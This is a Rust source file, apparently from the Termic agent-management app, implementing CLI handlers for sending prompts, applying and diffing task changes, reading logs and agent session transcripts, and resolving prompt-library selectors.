        "no_agent" | "no_session" | "not_capable" | "flags_useless" | "ambiguous"
        | "not_sendable" | "tab_not_live" => ErrorCode::Unsupported,
        // The resolver's cache trailed the store: the tab closed between
        // resolution and delivery.
        "unknown_tab" => ErrorCode::NotFound,
        _ => ErrorCode::Internal,
    };
    (code, msg.trim().to_string())
}

fn handle_send(req: &Request, host: &dyn CliHost, sink: &mut dyn EventSink) -> Reply {
    let Command::Send {
        task, project, prompt, prompt_ref, resume, fresh, wait, timeout_ms, tab, now, cwd,
        caller_task,
    } = &req.cmd
    else {
        unreachable!("handle_send called with a non-send command")
    };
    let id = &req.id;
    if prompt.trim().is_empty() && prompt_ref.is_none() {
        return Reply::err(id, ErrorCode::BadRequest, "the prompt is empty");
    }
    // clap guards this in the shipped CLI; the wire guard keeps a
    // hand-rolled client from silently getting one behavior of the two.
    if *resume && *fresh {
        return Reply::err(id, ErrorCode::BadRequest, "resume and fresh are mutually exclusive");
    }
    if tab.is_some() && (*resume || *fresh) {
        return Reply::err(
            id,
            ErrorCode::BadRequest,
            "--tab targets a tab that is already open; drop --resume/--fresh",
        );
    }
    // Same shape of guard, same reason: `now` is about an agent that is
    // RUNNING, and resume/fresh are about one that is not.
    if *now && (*resume || *fresh) {
        return Reply::err(
            id,
            ErrorCode::BadRequest,
            "--now skips a running agent's queue; drop --resume/--fresh",
        );
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(
        &projects,
        &tasks,
        task.as_deref(),
        project.as_deref(),
        cwd.as_deref(),
    ) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
    };
    let target = match tab.as_deref().map(|sel| resolve_tab_selector(host, &t, sel)).transpose() {
        Ok(rt) => rt,
        Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
    };
    // When a spawned child replies to its parent without --tab, forward the
    // initiating parent tab (`spawned_by_tab`) directly to the webview store so
    // exact live tab resolution wins even while Rust's snapshot lags, and a
    // stale ID can never fall through to strip-index or title matching.
    let preferred_tab_id = if target.is_none() && !*resume && !*fresh {
        caller_task
            .as_deref()
            .and_then(|cid| tasks.iter().find(|c| c.id == cid && !c.archived))
            .filter(|caller| caller.spawned_by.as_deref() == Some(t.id.as_str()))
            .and_then(|caller| caller.spawned_by_tab.as_deref())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string)
    } else {
        None
    };

    // `-P` resolves against the live prompt library BEFORE anything is
    // delivered or respawned (the handle_new fail-fast rule).
    let prompt: String = match prompt_ref.as_deref() {
        Some(sel) => {
            match resolve_prompt_ref(host, sel, Some(prompt.as_str())) {
                Ok(p) => p,
                Err(e) => return Reply { id: id.clone(), ok: false, data: None, error: Some(e) },
            }
        }
        None => prompt.clone(),
    };

    // Register delivery interest BEFORE the webview learns the id (the
    // handle_new rule): a fast report can never race past us.
    let prompt_id = uuid::Uuid::new_v4().simple().to_string();
    host.prompt_reports().expect(&prompt_id);

    let params = serde_json::json!({
        "taskId": t.id,
        "prompt": prompt,
        "promptId": prompt_id,
        "resume": resume,
        "fresh": fresh,
        "wait": wait,
        "now": now,
        "tabId": target.as_ref().map(|rt| rt.id.as_str()),
        "preferredTabId": preferred_tab_id,
    });
    // Idle ticks keep the CLI's 30s read timeout honest while a
    // respawned agent boots; there is no payload progress to forward.
    let mut sink_dead = false;
    let value = {
        let mut on_progress = |p: RpcProgress| {
            if sink_dead {
                return;
            }
            if matches!(p, RpcProgress::Idle) {
                sink_dead = sink.emit(&StreamEvent::heartbeat(id)).is_err();
            }
        };
        host.rpc_stream("send_prompt", params, SEND_TIMEOUT, &mut on_progress)
    };
    let value = match value {
        Ok(v) => v,
        Err(e) => {
            host.prompt_reports().forget(&prompt_id);
            let (code, msg) = parse_send_error(&e);
            return Reply::err(id, code, msg);
        }
    };
    let mode = value
        .get("mode")
        .and_then(|m| m.as_str())
        .unwrap_or(proto::send_mode::DELIVERED)
        .to_string();
    let capable = value.get("capable").and_then(|c| c.as_bool()).unwrap_or(true);
    let effective_tab_id = target.as_ref().map(|rt| rt.id.clone()).or_else(|| {
        value
            .get("tabId")
            .and_then(|v| v.as_str())
            .filter(|s| !s.is_empty())
            .map(str::to_string)
    });
    if mode == proto::send_mode::QUEUED {
        let _ = sink.emit(&StreamEvent::queued(id));
    }

    if !*wait {
        // Delivered mode already confirmed inside the RPC (the handler
        // awaits the tracked injection); queued/spawned stay unconfirmed
        // by design, exactly like `new` without --wait.
        host.prompt_reports().forget(&prompt_id);
        return Reply::ok(
            id,
            ReplyData::Send(proto::SendData { task_id: t.id, mode, capable, wait: None }),
        );
    }
    let deadline = timeout_ms.map(|ms| Instant::now() + Duration::from_millis(ms));
    let queued = mode == proto::send_mode::QUEUED;
    let watch = watch_agent(
        host,
        WatchOpts {
            req_id: id,
            task_id: &t.id,
            tab_id: effective_tab_id.as_deref(),
            prompt_id: Some(&prompt_id),
            deadline,
            strict_target: false,
            queued,
            // Never trust a pre-existing done as OUR turn settling, with
            // or without --tab. Per-tab state removes sibling pollution
            // but not the race on the target itself: the cache trails
            // the store by the push debounce, and the tab you target is
            // OFTEN one showing a stale done badge from its last turn,
            // which would read as an instant false exit 0 the moment
            // delivery confirms. (`tab -p` differs: its tab is brand
            // new, so any done it shows is genuinely ours.)
            trust_done: false,
        },
        sink,
    );
    match watch {
        Ok(result) => Reply::ok(
            id,
            ReplyData::Send(proto::SendData {
                task_id: t.id,
                mode,
                capable,
                wait: Some(result),
            }),
        ),
        Err(e) => {
            // Every Err path inside watch_agent already releases the
            // report; this is drift insurance so a future path can
            // never leak a stranded prompt id (forget is idempotent).
            host.prompt_reports().forget(&prompt_id);
            Reply { id: id.clone(), ok: false, data: None, error: Some(e) }
        }
    }
}

// ───────────────────────────── apply / diff ──────────────────────────

fn first_line(s: &str) -> &str {
    s.lines().find(|l| !l.trim().is_empty()).unwrap_or("").trim()
}

fn handle_apply(id: &str, host: &dyn CliHost, task: &str, project: Option<&str>) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    // Explicit name only, like archive: this verb writes into the
    // user's main checkout.
    let t = match resolve_by_name(&projects, &tasks, task, project) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    match host.apply_diff(&t.id) {
        Ok(r) => Reply::ok(
            id,
            ReplyData::Apply(proto::ApplyData {
                task_id: t.id,
                tracked_files: r.tracked_files as u64,
                untracked_files: r.untracked_files as u64,
            }),
        ),
        // The app's own three failure modes, each with its pinned
        // message + exit class (docs/plans/cli.md, Command surface).
        Err(crate::SendDiffError::MainCheckout) => Reply::err(
            id,
            ErrorCode::Unsupported,
            "this task IS the main checkout, there is nothing to apply",
        ),
        Err(crate::SendDiffError::DirtyMain) => Reply::err(
            id,
            ErrorCode::BadRequest,
            "the main checkout has uncommitted changes. Commit or stash there first, then rerun.",
        ),
        Err(crate::SendDiffError::Conflict { main, detail }) => Reply::err(
            id,
            ErrorCode::ApplyConflict,
            format!(
                "apply left the main checkout at {main} CONFLICTED; resolve or reset there ({})",
                first_line(&detail)
            ),
        ),
        Err(e) => Reply::err(id, ErrorCode::Internal, format!("apply failed ({})", e.message())),
    }
}

fn handle_diff(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    full: bool,
    cwd: Option<&str>,
) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    match host.diff_summary(&t.id) {
        Ok(s) => {
            // Reply lines cap at MAX_LINE_BYTES (1 MB) POST-JSON-escaping
            // (quotes/backslashes double, control bytes go 6x), so the
            // budgets measure ESCAPED bytes. A huge patch is truncated
            // with an explicit marker rather than turning the reply into
            // a connection error; the commit list gets a small budget of
            // its own since it rides the same line.
            const DIFF_BUDGET: usize = 850 * 1024;
            const COMMITS_BUDGET: usize = 32 * 1024;
            let (commits, commits_cut) = proto::json_budget_prefix(&s.commits, COMMITS_BUDGET);
            let mut commits = commits.to_string();
            if commits_cut {
                commits.push_str("\n[commit list truncated]");
            }
            let diff = full.then(|| {
                let (kept, cut) = proto::json_budget_prefix(&s.diff, DIFF_BUDGET);
                if cut {
                    format!(
                        "{kept}\n[diff truncated to fit the wire; open the task in Termic for the rest]"
                    )
                } else {
                    s.diff.clone()
                }
            });
            Reply::ok(
                id,
                ReplyData::Diff(proto::DiffData {
                    task_id: t.id,
                    files_changed: s.files_changed as u64,
                    insertions: s.insertions as u64,
                    deletions: s.deletions as u64,
                    untracked: s.untracked as u64,
                    commits,
                    diff,
                }),
            )
        }
        Err(e) => Reply::err(id, ErrorCode::Internal, format!("diff failed ({e})")),
    }
}

// ───────────────────────────── logs ──────────────────────────────────

#[allow(clippy::too_many_arguments)]
fn handle_logs(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    shell: bool,
    tab: Option<&str>,
    last_bytes: Option<u64>,
    cwd: Option<&str>,
    reach: TabReach,
) -> Reply {
    if shell && tab.is_some() {
        return Reply::err(
            id,
            ErrorCode::BadRequest,
            "--shell targets the aux terminal, which is not a strip tab; drop one of the flags",
        );
    }
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let kind = if shell { "aux" } else { "agent" };
    let pty = match tab {
        Some(sel) => {
            let rt = match resolve_tab_selector_with(host, &t, sel, reach) {
                Ok(rt) => rt,
                Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
            };
            match host.find_tab_pty(&t.id, &rt.id) {
                Ok(p) => p,
                Err(e) => return Reply::err(id, ErrorCode::Unsupported, e),
            }
        }
        None => match host.find_role_pty(&t.id, kind) {
            Ok(p) => p,
            Err(e) => return Reply::err(id, ErrorCode::Unsupported, e),
        },
    };
    let max = last_bytes.map(|b| b as usize).unwrap_or(usize::MAX);
    match host.pty_logs(&pty, max) {
        Ok((bytes, truncated)) => {
            // Reply lines cap at MAX_LINE_BYTES (1 MB) POST-JSON-escaping
            // (an ANSI-heavy stream inflates up to 6x), so the tail is
            // bounded by ESCAPED size, keeping the newest output.
            const LOGS_BUDGET: usize = 850 * 1024;
            let text = String::from_utf8_lossy(&bytes);
            let (kept, cut) = proto::json_budget_suffix(&text, LOGS_BUDGET);
            Reply::ok(
                id,
                ReplyData::Logs(proto::LogsData {
                    task_id: t.id,
                    source: kind.into(),
                    data: kept.to_string(),
                    truncated: truncated || cut,
                }),
            )
        }
        Err(e) => Reply::err(id, ErrorCode::Internal, e),
    }
}

// ───────────────────────────── result ────────────────────────────────

use termic_remote::transcript::{claude_project_dir_name, last_turn_text, LastTurn};

/// Where a task's files are: this computer, or its server's box
/// (task_host.rs), so a server task's transcript is read where its agent
/// wrote it.
pub(crate) fn files_of(host: &dyn CliHost, t: &Task) -> crate::task_host::Host {
    let (projects, _) = host.projects_tasks();
    projects.iter().find(|p| p.id == t.project_id).map(crate::task_host::Host::for_project).unwrap_or(crate::task_host::Host::Local)
}

/// The claude session transcript of `t`, or why there is none. Shared by
/// `result` (the last message) and the remote transcript (every turn).
pub(crate) fn claude_transcript_file(host: &dyn CliHost, t: &Task) -> Result<(PathBuf, crate::task_host::Host), proto::ErrorBody> {
    let err = |code: ErrorCode, message: String| proto::ErrorBody { code, message, data: None };
    // Transcript layout is agent-specific; claude's JSONL is the one
    // reader shipped (docs/plans/cli.md: the RESULT.md file drop stays
    // the agent-agnostic floor).
    let (base, config_dir) = host.agent_base_and_dir(t);
    if base != "claude" {
        return Err(err(
            ErrorCode::Unsupported,
            format!(
                "result reads claude session transcripts and this task's agent is \"{}\". Use the file convention instead: prompt the agent to write RESULT.md, then read it from the task path.",
                t.cli
            ),
        ));
    }
    let fs = files_of(host, t);
    let home = if fs.is_server() { fs.home() } else { host.home_dir() };
    let Some(home) = home else {
        return Err(err(ErrorCode::Internal, "no home directory".into()));
    };
    // The agent's own config dir first (a clone, or `CLAUDE_CONFIG_DIR` in
    // its Settings env, which is where it writes), then the default one,
    // for sessions started before the variable was set. Server tasks keep
    // the box's default: its agents' env is not known here. Docker tasks
    // are not covered: their container writes under termic's
    // docker-agents mount, which neither dir is.
    let default_dir = home.join(".claude");
    let dirs: Vec<PathBuf> = config_dir
        .filter(|d| !fs.is_server() && *d != default_dir)
        .into_iter()
        .chain([default_dir])
        .map(|d| d.join("projects").join(claude_project_dir_name(&t.path)))
        .collect();
    // A stored per-tab session id pins the transcript (repo-root tasks);
    // otherwise the newest .jsonl of the task's cwd is the session
    // `--continue` would resume (worktree tasks).
    // Every agent tab with an id, the default first: picking the default
    // tab before asking for its id lost the chat when another tab (or the
    // right split) held the only one.
    let mut tabs: Vec<_> = t
        .persisted_tabs
        .iter()
        .chain(&t.right_split_tabs)
        .filter(|p| p.cli == t.cli || p.cli == "claude")
        .filter_map(|p| Some((p.is_default, p.session_id.as_deref()?)))
        .collect();
    tabs.sort_by_key(|(d, _)| !d);
    let pinned = tabs
        .iter()
        .flat_map(|(_, s)| dirs.iter().map(move |d| d.join(format!("{s}.jsonl"))))
        .find(|f| fs.is_file(f));
    // Main-checkout tasks SHARE their cwd with the user's own claude
    // sessions and any sibling main-checkout task; newest-in-dir would
    // happily serve someone else's conversation as this task's result.
    // Worktree cwds are exclusive to the task, so newest is safe there.
    if pinned.is_none() && t.is_main_checkout {
        return Err(err(
            ErrorCode::Unsupported,
            "this task shares the project checkout, so its transcript cannot be identified. Use the file convention instead: prompt the agent to write RESULT.md, then read it from the task path.".into(),
        ));
    }
    let file = pinned.or_else(|| dirs.iter().find_map(|d| fs.newest_with_ext(d, "jsonl"))).ok_or_else(|| {
        err(ErrorCode::NotFound, "no claude session transcript found for this task (has the agent replied yet?)".into())
    })?;
    Ok((file, fs))
}

/// `CliHost::agent_base_and_dir` over one profile's agents.
fn agent_base_and_dir_in(mut agents: Vec<crate::Agent>, agent_id: &str, home: &Path) -> (String, Option<PathBuf>) {
    let base = crate::docker::base_agent_id(&agents, agent_id).to_string();
    // A clone with no env of its own runs with its parent's.
    if let Some(resolved) = crate::agent_dirs::resolve_agent(&agents, agent_id) {
        if let Some(a) = agents.iter_mut().find(|a| a.id == agent_id) {
            a.env = resolved.env;
        }
    }
    (base, crate::agent_dirs::instance_config_dir(&agents, agent_id, home))
}

/// termic_remote::transcript::codex_rollout on a box: the rollout named for
/// the session, else the newest of the last 400 whose first line (its
/// `session_meta`) names the task's folder; its contents.
// shortcut: word-splits the file list, so a $HOME with a space finds nothing; fine for server homes, quote through `find -print0` if one shows up.
const CODEX_ROLLOUT_SH: &str = r#"d="$HOME/.codex/sessions"
if [ -n "$2" ]; then f=$(ls -r "$d"/*/*/*/*-"$2".jsonl 2>/dev/null | head -n 1); [ -n "$f" ] && exec cat -- "$f"; exit 0; fi
for f in $(ls -r "$d"/*/*/*/*.jsonl 2>/dev/null | head -n 400); do
  head -n 1 "$f" | grep -qF "\"cwd\":\"$1\"" && exec cat -- "$f"
done"#;

fn codex_rollout_on_box(fs: &crate::task_host::Host, cwd: &str, sid: Option<&str>) -> Result<String, String> {
    let out = fs.run_sh(CODEX_ROLLOUT_SH, &[cwd, sid.unwrap_or("")])?;
    if out.trim().is_empty() {
        return Err("no Codex session for this task yet (has the agent replied?)".into());
    }
    Ok(out)
}

/// Whether `transcript_turns` can read a task's conversation: the agents
/// whose session logs it parses, on this computer or a server. Everything
/// else is driven from its terminal, which every agent has.
pub(crate) fn chat_supported(cli: &str, on_server: bool) -> bool {
    matches!(cli, "claude" | "codex" | "agy" | "antigravity") || (!on_server && LOCAL_CHAT_AGENTS.contains(&cli))
}

/// Agents whose conversations are read from this computer's own files only
/// (termic_remote::transcript_<agent>.rs); a server task's are on its box.
const LOCAL_CHAT_AGENTS: &[&str] = &["pi", "omp", "opencode", "copilot", "grok", "cursor", "devin", "muse"];

/// Why a task in the project's own checkout shows no chat (phones, the
/// transcript view): its folder is shared with other sessions.
const SHARED_CHECKOUT_CHAT: &str = "This task works in the project's own folder, which other sessions share, so its chat can't be told apart. The Terminal tab shows it.";

/// The questions of the AskUserQuestion Claude is asking in `t`, from its
/// transcript (screen::attach_quiz checks them against the screen).
pub(crate) fn claude_quiz(host: &dyn CliHost, t: &Task) -> Option<Vec<termic_remote::wire::QuizItem>> {
    let (file, fs) = claude_transcript_file(host, t).ok()?;
    // Asked only while one is on screen, so it is near the end: read from there.
    if !fs.is_server() {
        return termic_remote::transcript::last_quiz_file(&file).ok()?;
    }
    termic_remote::transcript::last_quiz(&fs.read_to_string(&file).ok()?)
}

/// The questions of the request_user_input Codex is asking in `t`, from its
/// rollout (screen::attach_codex_quiz checks them against the screen).
pub(crate) fn codex_quiz(host: &dyn CliHost, t: &Task) -> Option<Vec<termic_remote::wire::QuizItem>> {
    let sid = t.persisted_tabs.iter().chain(&t.right_split_tabs).filter(|p| p.cli == t.cli && p.session_id.is_some()).max_by_key(|p| p.is_default).and_then(|p| p.session_id.clone());
    if sid.is_none() && t.is_main_checkout {
        return None;
    }
    let fs = files_of(host, t);
    if fs.is_server() {
        return termic_remote::transcript::last_codex_quiz(&codex_rollout_on_box(&fs, &t.path, sid.as_deref()).ok()?);
    }
    let made = chrono::DateTime::parse_from_rfc3339(&t.created).ok().map(std::time::SystemTime::from);
    let file = termic_remote::transcript::codex_rollout(&host.home_dir()?.join(".codex").join("sessions"), sid.as_deref(), &t.path, made)?;
    termic_remote::transcript::last_codex_quiz_file(&file).ok()?
}

/// The questions of the ask_question agy is asking in `t`, from its
/// conversation on this computer (screen::attach_agy_quiz checks them).
/// A server task's conversation is not fetched for this.
pub(crate) fn agy_quiz(host: &dyn CliHost, t: &Task) -> Option<Vec<termic_remote::wire::QuizItem>> {
    if files_of(host, t).is_server() {
        return None;
    }
    let sid = t.persisted_tabs.iter().chain(&t.right_split_tabs).filter(|p| p.cli == t.cli && p.session_id.is_some()).max_by_key(|p| p.is_default).and_then(|p| p.session_id.clone());
    if sid.is_none() && t.is_main_checkout {
        return None;
    }
    let made = chrono::DateTime::parse_from_rfc3339(&t.created).ok().map(std::time::SystemTime::from);
    let dir = host.home_dir()?.join(".gemini/antigravity-cli/conversations");
    termic_remote::transcript::last_agy_quiz(&termic_remote::transcript::antigravity_conversation(&dir, sid.as_deref(), &t.path, made)?)
}

pub(crate) fn transcript_turns(host: &dyn CliHost, task: &str, tab: Option<&str>) -> Result<(String, Vec<termic_remote::wire::Turn>), String> {
    let (projects, tasks) = host.projects_tasks();
    let mut t = resolve_by_name(&projects, &tasks, task, None).map_err(|e| e.message)?.clone();
    if let Some(tab) = tab {
        t = as_tab(t, tab)?;
    }
    if LOCAL_CHAT_AGENTS.contains(&t.cli.as_str()) && files_of(host, &t).is_server() {
        return Err("This agent's chat shows for tasks on this computer. The Terminal tab shows it.".into());
    }
    if matches!(t.cli.as_str(), "codex" | "agy" | "antigravity") || LOCAL_CHAT_AGENTS.contains(&t.cli.as_str()) {
        let fs = files_of(host, &t);
        if fs.is_server() {
            let sid = t.persisted_tabs.iter().chain(&t.right_split_tabs).filter(|p| p.cli == t.cli && p.session_id.is_some()).max_by_key(|p| p.is_default).and_then(|p| p.session_id.clone());
            if t.cli != "codex" {
                // Antigravity's chat is a SQLite file: fetched whole from the
                // box and read here. Found by the conversation id its hooks
                // reported (scanning the box's conversations is too much to
                // fetch), so it shows once the agent has started one.
                let sid = sid.ok_or("The chat shows here once Antigravity has started a conversation. The Terminal tab shows it meanwhile.")?;
                if sid.contains(['/', '\\']) || sid.contains("..") {
                    return Err("unexpected conversation id".into());
                }
                let home = fs.home().ok_or("no home directory on the server")?;
                let db = fs.read_bytes(&home.join(".gemini/antigravity-cli/conversations").join(format!("{sid}.db")))
                    .map_err(|e| format!("could not read the conversation on the server ({e})"))?;
                let local = std::env::temp_dir().join(format!("termic-agy-{}-{sid}-{}.db", std::process::id(), std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_nanos()));
                std::fs::write(&local, db).map_err(|e| e.to_string())?;
                let turns = termic_remote::transcript::read_antigravity(&local);
                let _ = std::fs::remove_file(&local);
                return Ok((t.id, turns?));
            }
            if sid.is_none() && t.is_main_checkout {
                return Err(SHARED_CHECKOUT_CHAT.into());
            }
            let jsonl = codex_rollout_on_box(&fs, &t.path, sid.as_deref())?;
            return Ok((t.id, termic_remote::transcript::parse_codex_jsonl(&jsonl)));
        }
        let home = host.home_dir().ok_or("no home directory")?;
        // The id the agent reported for the task's tab (agent_hooks.rs):
        // Codex's session, agy's conversation, and the others' that report one.
        let sid = t.persisted_tabs.iter().chain(&t.right_split_tabs).filter(|p| p.cli == t.cli && p.session_id.is_some()).max_by_key(|p| p.is_default).and_then(|p| p.session_id.clone());
        // Without it, the folder decides, and a shared checkout's folder
        // is also the user's own sessions' and any sibling task's.
        if sid.is_none() && t.is_main_checkout {
            return Err(SHARED_CHECKOUT_CHAT.into());
        }
        // A session found by folder must be newer than the task (GH #505).
        let made = chrono::DateTime::parse_from_rfc3339(&t.created).ok().map(std::time::SystemTime::from);
        let turns = termic_remote::transcript::other_agent(&t.cli, &home, &t.path, sid.as_deref(), made)?;
        return Ok((t.id, turns));
    }
    // This answers a person on a phone, not an agent: the CLI's advice
    // (write RESULT.md) is no use to them.
    let file = claude_transcript_file(host, &t).map_err(|e| if t.is_main_checkout && e.code == ErrorCode::Unsupported { SHARED_CHECKOUT_CHAT.to_string() } else { e.message })?;
    let (file, fs) = file;
    // On this computer, read from the end: a phone watching a working agent
    // asks every few seconds, and a long session's file runs to hundreds of
    // MB (726 MB: 659 ms a request read whole, 28 ms from the end). A
    // server's file still comes whole.
    if !fs.is_server() {
        let turns = termic_remote::transcript::parse_claude_file(&file).map_err(|e| format!("could not read the transcript ({e})"))?;
        return Ok((t.id, turns));
    }
    let jsonl = fs.read_to_string(&file).map_err(|e| format!("could not read the transcript ({e})"))?;
    Ok((t.id, termic_remote::transcript::parse_claude_jsonl(&jsonl)))
}


/// `t` as if `tab` were its main agent: its cli, and its session the only
/// one to find, so every reader below serves that tab's chat unchanged.
fn as_tab(mut t: Task, tab: &str) -> Result<Task, String> {
    let mut p = t.persisted_tabs.iter().chain(&t.right_split_tabs).find(|p| p.id == tab).cloned()
        .ok_or("That tab is closed on the computer.")?;
    p.is_default = true;
    t.cli = p.cli.clone();
    t.persisted_tabs = vec![p];
    t.right_split_tabs.clear();
    Ok(t)
}

fn handle_result(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t.clone(),
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let (file, fs) = match claude_transcript_file(host, &t) {
        Ok(f) => f,
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    // On this computer, read from the end (a long session's file runs to
    // hundreds of MB); a server's comes whole.
    let last = if fs.is_server() {
        fs.read_to_string(&file).map(|s| last_turn_text(&s)).map_err(|e| e.to_string())
    } else {
        termic_remote::transcript::last_turn_text_file(&file).map_err(|e| e.to_string())
    };
    let last = match last {
        Ok(l) => l,
        Err(e) => {
            return Reply::err(
                id,
                ErrorCode::Internal,
                format!("could not read {} ({e})", file.display()),
            );
        }
    };
    // the work-done signal can land a few ms before the turn's final line,
    // so an unfinished turn is retryable, never its earlier text.
    let text = match last {
        LastTurn::Finished(t) => t,
        LastTurn::Unfinished => {
            return Reply::err(id, ErrorCode::NotFound, "the agent's last turn is still being written to its transcript; retry in a moment");
        }
        LastTurn::NoText => return Reply::err(id, ErrorCode::NotFound, "the session transcript has no agent message yet"),
    };
    Reply::ok(
        id,
        ReplyData::LastResult(proto::ResultData {
            task_id: t.id,
            agent: t.cli.clone(),
            transcript: file.display().to_string(),
            text,
        }),
    )
}

// ──────────────────────── tabs + registry (GH #138) ──────────────────

/// `termic agents` (GH #138). Goes through the webview rather than
/// `host.agents()` on purpose: installed-ness comes from a login-shell probe
/// per agent that the webview already caches, and the same cached view is what
/// `new_tab` validates against. Reading the registry from Rust here would give
/// a second answer to "is this agent usable?" that could disagree with the one
/// that actually gates tab creation.
fn handle_agents(req: &Request, host: &dyn CliHost) -> Reply {
    let id = &req.id;
    let value = match host.rpc("list_agents", serde_json::json!({}), OPEN_TIMEOUT) {
        Ok(v) => v,
        Err(e) => return Reply::err(id, ErrorCode::Internal, &e),
    };
    let agents: Vec<proto::AgentEntry> =
        match serde_json::from_value(value.get("agents").cloned().unwrap_or_default()) {
            Ok(a) => a,
            Err(e) => {
                return Reply::err(id, ErrorCode::Internal, format!("bad list_agents reply: {e}"))
            }
        };
    Reply::ok(id, ReplyData::Agents(proto::AgentsData { agents }))
}

// ───────────────────────── prompt library (Phase 4) ──────────────────

/// One prompt as the webview's `list_prompts` RPC reports it: the live
/// store's computed view (overrides applied, deleted builtins absent,
/// disabled ones present with `enabled: false`).
#[derive(Debug, Clone, serde::Deserialize)]
struct PromptInfo {
    id: String,
    title: String,
    /// Empty when the RPC was asked for `bodies: false` (the list path,
    /// which discards them anyway); never resolve `-P` against such a
    /// fetch.
    body: String,
    builtin: bool,
    enabled: bool,
    modified: bool,
    /// Tagged "Code review" (v21). Absent from an older webview: untagged.
    #[serde(default)]
    review: bool,
    /// The prompt's labels, `code-review` among them when `review` is set.
    #[serde(default)]
    labels: Vec<String>,
}

/// The first enabled prompt tagged "Code review" with a body, as an exact
/// id selector: what `review` / `task_review` use when no prompt is named,
/// matching the Review a PR dialog's default.
fn default_review_selector(host: &dyn CliHost) -> Result<String, proto::ErrorBody> {
    let prompts = fetch_prompts(host, true)
        .map_err(|e| proto::ErrorBody { code: ErrorCode::Internal, message: e, data: None })?;
    prompts
        .iter()
        .find(|p| p.review && p.enabled && !p.body.trim().is_empty())
        .map(|p| p.id.clone())
        .ok_or_else(|| proto::ErrorBody {
            code: ErrorCode::NotFound,
            message: "no prompt is tagged for code review; tag one in Settings, Prompts, or name one with -P".into(),
            data: None,
        })
}

/// The `list_prompts` reply envelope. Deserializing the whole value
/// (rather than cloning a sub-array out of it) also makes a missing
/// `prompts` key fail loudly via serde, never read as an empty library.
#[derive(serde::Deserialize)]
struct ListPromptsReply {
    prompts: Vec<PromptInfo>,
}

/// The live prompt library, read from the webview AT REQUEST TIME. This
/// is the design, not a convenience: resolving against the store means
/// user overrides/renames/deletions are always current and unedited
/// builtins keep tracking shipped defaults (docs/plans/cli.md, Phase 4).
/// `bodies: false` skips the body payload (~16 KB of builtins alone)
/// for the list path, which never uses it.
fn fetch_prompts(host: &dyn CliHost, bodies: bool) -> Result<Vec<PromptInfo>, String> {
    let value = host.rpc("list_prompts", serde_json::json!({ "bodies": bodies }), OPEN_TIMEOUT)?;
    serde_json::from_value::<ListPromptsReply>(value)
        .map(|r| r.prompts)
        .map_err(|e| format!("bad list_prompts reply: {e}"))
}

/// Titles are user-authored with NO length cap in Settings, and reply
/// lines cap at MAX_LINE_BYTES post-escape: clip them for the wire so
/// one pasted-document title (or a large library of them) cannot break
/// the connection. Rows are otherwise bounded (ids are builtin slugs or
/// UUIDs, flags are fixed).
fn clip_title(s: &str) -> String {
    const TITLE_BUDGET: usize = 2 * 1024;
    let (kept, cut) = proto::json_budget_prefix(s, TITLE_BUDGET);
    if cut { format!("{kept}...") } else { s.to_string() }
}

/// Resolve a `-P/--library` selector, mirroring resolve_tab_selector's
/// identity philosophy: the stable id is the identity (`builtin:review`,
/// a custom prompt's UUID), the title a case-insensitive convenience.
/// Deleted builtins are simply absent from the list; DISABLED prompts
/// resolve (disabled = hidden from the dropdown, not dead). Documented
/// contract: pin ids in scripts, use titles interactively.
fn resolve_prompt_selector<'a>(
    prompts: &'a [PromptInfo],
    selector: &str,
) -> Result<&'a PromptInfo, proto::ErrorBody> {
    let err = |code: ErrorCode, message: String| proto::ErrorBody { code, message, data: None };
    // Trim once and match on the trimmed form: shell quoting and
    // copy-paste routinely add stray whitespace, and matching the raw
    // string would turn `-P "builtin:review "` into a NotFound for a
    // prompt that exists.
    let selector = selector.trim();
    // The shipped CLI pre-rejects an empty selector, but the wire is a
    // public surface of its own (handle_send's rule): without this, ""
    // title-matches the unnamed placeholder prompts the GUI's "New
    // prompt" button persists.
    if selector.is_empty() {
        return Err(err(ErrorCode::BadRequest, "the prompt selector is empty".into()));
    }
    // 1. The identity itself.
    if let Some(p) = prompts.iter().find(|p| p.id == selector) {
        return Ok(p);
    }
    // 2. Exact title, case-insensitive.
    let sel = selector.to_lowercase();
    let matches: Vec<&PromptInfo> =
        prompts.iter().filter(|p| p.title.to_lowercase() == sel).collect();
    match matches.as_slice() {
        [] => Err(err(
            ErrorCode::NotFound,
            format!("no prompt matches \"{selector}\"; see `termic prompts` for the library"),
        )),
        [one] => Ok(one),
        many => Err(err(
            ErrorCode::Ambiguous,
            format!(
                "\"{}\" matches more than one prompt: {}; use the id",
                clip_title(selector),
                many.iter()
                    .map(|p| format!("{} (id {})", clip_title(&p.title), p.id))
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
        )),
    }
}

/// Fold a resolved library body and the literal `-p` text into one
/// prompt: the body, one blank line, then the text. The blank line is
/// contract (documented composition), so BOTH edges of the seam are
/// normalized: all trailing whitespace on the body (a body ending in a
/// whitespace-only line is trivially produced by the Settings
/// textarea), and all leading whitespace on the text (piped stdin
/// often opens with blank lines, and `-p -` is the flagship handoff
/// input).
